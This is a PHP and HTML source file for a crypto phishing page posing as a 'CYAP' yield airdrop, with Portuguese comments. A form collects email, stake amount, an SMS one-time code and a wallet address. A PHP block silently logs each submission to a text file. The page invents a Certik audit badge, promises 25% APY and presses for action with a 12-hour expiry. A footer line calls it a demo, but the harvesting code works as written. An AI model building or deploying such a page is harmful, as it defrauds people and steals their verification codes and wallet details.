<?php
// Log avan�ado
$logFile = 'logs_cyap.txt';
if ($_POST) {
    $data = date('Y-m-d H:i:s') . " - " . json_encode($_POST) . "\n";
    file_put_contents($logFile, $data, FILE_APPEND);
    header('Location: dashboard.php?wallet=' . urlencode($_POST['wallet']));
    exit;
}
?>
<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <title>CYAP: Secure Yield Airdrop 2025 - EIP-7702 Compliant</title>
    <style>/* Mesmo CSS anterior, + .certik {background: #00ff00; padding: 10px;} */</style>
    <script src="https://cdn.jsdelivr.net/npm/web3@1.7.0/dist/web3.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/chart.js"></script>
</head>
<body>
    <div class="container">
        <header><h1>?? CYAP Protocol: Audited DeFi Yields</h1><p>Certik Verified 2025 | ZK-SNARKs Powered</p><div class="certik">? Certik Audit Passed</div></header>
        <div class="hero">
            <h2>$100 YIELD Airdrop + 25% APY: Connect Securely</h2>
            <p>Mitigate Impermanent Loss w/ Chainlink Oracles. EIP-7702 for Low-Gas TXs.</p>
            <button onclick="connectWallet()">Connect MetaMask/Trust � Secure 2FA</button>
            <div id="wallet-status"></div>
            <canvas id="yield-simulator"></canvas> <!-- Novo: Simulador personalizado -->
            <p>Seu Yield Estimado: <span id="yield-calc">$125 em 30 dias (baseado em balance)</span></p>
        </div>
        <div class="tech-info">
            <h3>Why Experts Trust CYAP</h3>
            <ul><li>Flash Loans: Borrow/Repay in 1 TX � No Liquidation Risk</li><li>Audit: Deployed on Polygon Testnet � Verify on Etherscan</li></ul>
        </div>
        <form method="POST">
            <input type="email" name="email" placeholder="Email for Whitelist" required>
            <input type="number" name="stake" placeholder="Stake Amount (USDT)" min="50">
            <input type="text" name="otp" placeholder="OTP (SMS Verified)" required>
            <input type="hidden" id="wallet" name="wallet">
            <button>Initiate Secure Staking</button>
        </form>
        <footer><p>Limited: 500 Spots | Expires 12h � Gas Rising!</p><small>Demo: Simula $5.9B perdas reais (Chainalysis 2025).</small></footer>
    </div>
    <script>
        function connectWallet() { /* Mesmo JS anterior + yield calc */ 
            // Simula: yield = balance * 0.25;
            document.getElementById('yield-calc').innerText = `$${parseFloat(100 * 1.25).toFixed(2)} em 30 dias`;
            simulateChart(); // Gr�fico
        }
    </script>
</body>
</html>
